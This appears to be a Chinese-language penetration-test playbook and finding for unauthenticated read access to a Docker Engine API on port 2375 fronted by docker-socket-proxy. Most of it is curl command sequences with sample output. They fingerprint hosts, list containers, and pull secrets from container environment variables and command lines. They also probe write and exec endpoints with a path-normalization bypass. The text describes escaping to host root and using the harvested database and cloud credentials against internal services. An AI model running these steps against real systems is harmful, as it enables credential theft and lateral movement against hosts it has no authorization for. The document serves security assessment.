# Docker Engine API 2375 + docker-socket-proxy 只读未授权

## 前置条件
- 能从内网/被测网段访问目标 `<HOST>:2375`（常见于 10.x/172.16-31.x/192.168.x 内网段，需先有任意一个内网落点或代理出口）。
- 无需任何凭据：不需要 `Authorization: Bearer`、`X-Registry-Auth`、客户端证书。
- 本机若配了 HTTP 代理，curl 一律加 `--noproxy "*"`，否则结论会被代理污染。
- 建议每发间隔 ≥1.1s，单线程，避免把 Engine API 当扫描器打。

## 判据（三条全绿才算成立）
1. `GET /version` → 200 且 JSON 含 `ApiVersion`；
2. `GET /containers/json?all=1` → 200 且返回数组（元素含 Id/Names/Image/Command）；
3. `GET /containers/<id>/json` → 200 且含 `Config.Env`。

反证：`/containers/json?all=1` 在无鉴权头下回 401/403，或 `/containers/<id>/top` 不可达 ⇒ “未授权读取”不成立。

## 复现步骤

```bash
T=http://<HOST>:2375

# 1) 引擎版本 / API 版本（决定后续是否要加 /v1.xx 前缀）
curl -s --noproxy "*" "$T/version"
# 200 {"Version":"29.9.2","ApiVersion":"1.56","MinAPIVersion":"1.40","Os":"linux","Arch":"amd64"}

# 2) 宿主指纹：主机名、OS、CPU/内存、容器与镜像数量、DockerRootDir
curl -s --noproxy "*" "$T/info"
# 200 {"Name":"<hostname>","OperatingSystem":"Ubuntu 24.04.5 LTS","NCPU":2,
#      "MemTotal":3904913408,"Containers":19,"ContainersRunning":19,"Images":19}

# 3) 全量容器清单（含已停止：all=1）
curl -s --noproxy "*" "$T/containers/json?all=1"
# 重点看每条 Command：长驻容器启动参数里常直接带 --app-secret= / --db-pass= / --api-key=

# 4) 逐容器 inspect —— 主战利品面
curl -s --noproxy "*" "$T/containers/<CONTAINER_ID>/json"
# 提取：.Config.Env（数据库口令、JWT/App Secret、云厂商 AK/SK、第三方 API key）
#       .Mounts（宿主敏感目录、配置文件、证书）
#       .HostConfig（Binds、Privileged、NetworkMode、PidMode）
#       .NetworkSettings.Networks（内网拓扑、其它容器别名）

# 5) 容器进程表（等价 ps aux，确认运行态与真实启动命令）
curl -s --noproxy "*" "$T/containers/<CONTAINER_ID>/top?ps_args=aux"

# 6) 如果目标是 socket-proxy，把 proxy 自己 inspect 一遍 —— 直接读出完整 allow/deny 矩阵
curl -s --noproxy "*" "$T/containers/<PROXY_CONTAINER_ID>/json" \
  | python -c "import sys,json;d=json.load(sys.stdin);print(d['Config']['Image']);print('\n'.join(d['Config']['Env']));print(d['HostConfig']['Binds'],d['HostConfig']['Privileged'])"
# 典型输出：
#   tecnativa/docker-socket-proxy 或 haproxy 包装
#   CONTAINERS=1 INFO=1 VERSION=1 PING=1 EVENTS=1
#   POST=0 EXEC=0 IMAGES=0 NETWORKS=0 VOLUMES=0 SECRETS=0
#   ALLOW_START=0 ALLOW_STOP=0 ALLOW_RESTARTS=0
#   Binds=["/var/run/docker.sock:/var/run/docker.sock"] Privileged=true
```

## 写面/执行面阴性对照（必做，防止把“只读”误报成 RCE）

```bash
curl -s -o /dev/null -w '%{http_code}\n' --noproxy "*" -X POST \
  -H 'Content-Type: application/json' -d '{}' "$T/containers/create"
curl -s -o /dev/null -w '%{http_code}\n' --noproxy "*" -X POST \
  -H 'Content-Type: application/json' -d '{}' "$T/v1.56/containers/create"
curl -s -o /dev/null -w '%{http_code}\n' --noproxy "*" -X POST \
  -H 'Content-Type: application/json' -d '{}' "$T//containers/create"   # 双斜杠，防规范化绕过单发误判
curl -s -o /dev/null -w '%{http_code}\n' --noproxy "*" -X POST \
  -H 'Content-Type: application/json' -d '{}' "$T/containers/<ID>/exec"
curl -s -o /dev/null -w '%{http_code}\n' --noproxy "*" "$T/images/json"
```

判读：
- 全部 `403` + `<h1>403 Forbidden</h1> Request forbidden by administrative rules.` ⇒ 确认为 socket-proxy 默认拒绝策略，**未获得宿主执行位**，结论只写“未授权读取/凭据泄露”。
- 任一条 `200/201` ⇒ 写面或 exec 面是开的，可继续做容器创建 → 挂载宿主 `/` → 逃逸拿宿主 root（此时才按 rce/privesc 定性）。
- `404` 而 `/version` 正常 ⇒ 该路径未在 proxy 白名单暴露（不是鉴权问题）。

## 常见失败原因
| 现象 | 原因 | 处理 |
|---|---|---|
| `connection refused` / 超时 | 2375 未监听或仅绑 127.0.0.1 / 有防火墙 | 换 2376(TLS)、扫同段其它主机；确认是否只有 socket-proxy 端口在跑 |
| `401 Unauthorized` | 走的是 TLS 客户端证书（2376）或前置了 auth | 走 2375 明面；或找 proxy 的 2375 侧口 |
| `/version` 200 但 `/containers/json` 403 | proxy 的 `CONTAINERS=0` | 只读面被关，改试 `/info`、`/events`、`/_ping`，价值大幅下降 |
| 返回 HTML/SPA 首页 | 打到了反代默认站或端口错配 | 换协议/端口，检查 `Server` 头与响应长度 |
| `curl` 报代理错误 | 本机全局代理 | 加 `--noproxy "*"` |
| 返回 200 但 body 为空 | 部分 proxy 对 HEAD/OPTIONS 空回 | 用 GET，别用 HEAD 判据 |

## 本目标实测结论（脱敏）
- 两台宿主：`<HOST_A>:2375`（19 容器全运行，19 镜像）、`<HOST_B>:2375`（7 容器全运行）。
- 读到的敏感面：容器 `Command` 内明文 `--app-name=<APP> --app-secret=<REDACTED>`；逐容器 `Config.Env` 全量。
- 运行态组件指纹：`portainer/agent:2.45.1` 等，`/top` 可读进程表。
- 写/exec 面：`create`、`exec`、`images` 等 7 条路径全部 403，边界真实存在。

## 拿到 Env 之后
1. 把每个容器的 `Config.Env` 拉平成清单，按类型分（DB / Redis / S3 / JWT / 第三方 API / SMTP）。
2. 用这些凭据去连对应内网服务（MySQL/Redis/MinIO），先只做 `SELECT 1` / `PING` / `list-buckets` 这类只读验证。
3. 容器名的命名习惯往往直接暴露业务拓扑（`*-api`、`*-admin`、`*-db`、`vpscenter`、`portainer`），据此排下一步优先级。